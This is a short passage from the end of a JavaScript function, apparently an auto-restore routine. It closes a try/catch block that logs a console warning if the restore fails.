  } catch (e) { console.warn("[AUTO] restore:", e); }
});